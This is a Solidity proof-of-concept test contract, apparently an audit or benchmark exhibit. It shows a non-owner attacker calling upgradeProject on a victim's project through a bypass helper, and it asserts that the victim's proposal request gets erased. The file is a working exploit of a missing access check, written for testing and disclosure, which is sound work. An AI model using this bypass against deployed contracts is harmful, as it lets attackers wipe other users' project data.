// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("victim-project-l09");

        // Victim creates a project with a proposal request (normal usage).
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "serverURL");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "setup: proposal request not set");

        // Attacker (non-owner) resets the victim's project.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject did not succeed for non-owner");

        // Harmful effect: victim's proposal request ID was erased.
        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "project proposal request was not reset");
    }
}
